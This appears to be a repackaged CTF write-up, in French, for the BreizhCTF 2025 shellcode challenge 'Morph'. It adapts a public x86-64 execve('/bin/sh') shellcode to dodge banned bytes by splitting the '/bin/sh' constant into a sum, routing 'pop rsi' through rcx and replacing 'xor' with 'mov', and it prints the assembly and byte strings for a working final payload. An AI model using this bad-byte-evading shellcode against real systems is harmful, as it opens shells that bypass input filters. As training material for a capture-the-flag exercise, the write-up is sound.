# Writeup - Morph

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-475E84E8A6B8D174`
> Repository: BreizhCTF/breizhctf-2025
> Original path: pwn/morph/solve/WRITEUP.md
> Source: https://github.com/BreizhCTF/breizhctf-2025/blob/a01a4f3b2a3c6df7f89a9176078272046fc1e118/pwn/morph/solve/WRITEUP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** Breizhctf 2025
**Difficulty:** 

## Description

On prend le premier shellcode dispo sur internet : https://shell-storm.org/shellcode/files/shellcode-909.html On peut vérifier si notre shellcode contient les opcodes bannis sur : https://shell-storm.org/online/Online-Assembler-and-Disassembler/ Dans ce cas-là on tombe sur des opcodes bannis, on va donc aller modifier les instructions problématiques par d'autres instructions équivalentes dans notre contexte.

## Concept

On prend le premier shellcode dispo sur internet : https://shell-storm.org/shellcode/files/shellcode-909.html On peut vérifier si notre shellcode contient les opcodes bannis sur : https://shell-storm.org/online/Online-Assembler-and-Disassembler/ Dans ce cas-là on tombe sur des opcodes bannis, on va donc aller modifier les instructions problématiques par d'autres instructions équivalentes dans notre contexte.

## Objective

Reproduce the documented solution for Writeup - Morph and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solve
- Problème 1 : b
- Problème 2 : pop rsi
- Problème 3 : xor

## Phases

### exploitation: Solve

On prend le premier shellcode dispo sur internet : https://shell-storm.org/shellcode/files/shellcode-909.html On peut vérifier si notre shellcode contient les opcodes bannis sur : https://shell-storm.org/online/Online-Assembler-and-Disassembler/ Dans ce cas-là on tombe sur des opcodes bannis, on va donc aller modifier les instructions problématiques par d'autres instructions équivalentes dans notre contexte.

Documented artifact:
mov rax, 0x68732f6e69622f
	push rax
	push rsp
	pop rdi
	xor eax, eax
	push rax
	mov al, 59
	push rsp
	pop rdx
	push rsp
	pop rsi
	syscall

### analysis: Problème 1 : b

Le "b" est banni, impossible de noter /bin/bash ou /bin/sh, il faut donc ruser : on divise la valeur décimale de /bin/sh en deux valeurs qu'on additionne, et hop. On aurait aussi pu faire une soustraction, un xor, peu importe !

Documented artifact:
; Instructions avec b
	mov rax, 0x68732f6e69622f
	push rax
; "\x48\xb8\x2f\x62\x69\x6e\x2f\x73\x68\x00"

; Instructions sans b
	mov rdx, 0x343997b734b117
	mov rcx, 0x343997b734b118
	add rdx, rcx
	push rdx
; "\x48\xba\x17\xb1\x34\xb7\x97\x39\x34\x00\x48\xb9\x18\xb1\x34\xb7\x97\x39\x34\x00\x48\x01\xca\x52"

### analysis: Problème 2 : pop rsi

L'opcode de pop rsi est \x5e et est banni, on va donc le contourner : on passe par le registre rcx en intermédiaire.

Documented artifact:
; Instructions avec pop rsi
	pop rsi
	syscall
; "\x5e\x0f\x05"

; Instructions sans pop rsi
	pop rcx
	mov rsi, rcx
	syscall
; "\x59\x48\x89\xce\x0f\x05"

### analysis: Problème 3 : xor

Certains xor utilisent l'opcode \x31, on va donc utiliser mov reg, 0 à la place. Ça prend plus de place, mais ça fonctionne !

Documented artifact:
; Instructions avec xor
	xor eax, eax
	push rax
; "\x31\xc0\x50"

; Instructions sans xor
	mov rcx, 0
	push rcx
; "\x48\xc7\xc1\x00\x00\x00\x00\x51"

### exploitation: Solution finale proposée

D'autres solutions (plus optimisées) existent, mais voici une solution qui fonctionne : Il suffit d'afficher le flag : cat /flag.txt <REDACTED_FLAG>

Documented artifact:
mov rdx, 0x343997b734b117
		mov rcx, 0x343997b734b118
		add rdx, rcx
		push rdx
		push rsp
		pop rdi
		mov rcx, 0
		push rcx
		mov al, 59
		push rsp
		pop rdx
		push rsp
		pop rcx
		mov rsi, rcx
		syscall

## Source

- Repository: `BreizhCTF/breizhctf-2025`
- Path: `pwn/morph/solve/WRITEUP.md`
- Commit: `a01a4f3b2a3c6df7f89a9176078272046fc1e118`
- URL: https://github.com/BreizhCTF/breizhctf-2025/blob/a01a4f3b2a3c6df7f89a9176078272046fc1e118/pwn/morph/solve/WRITEUP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
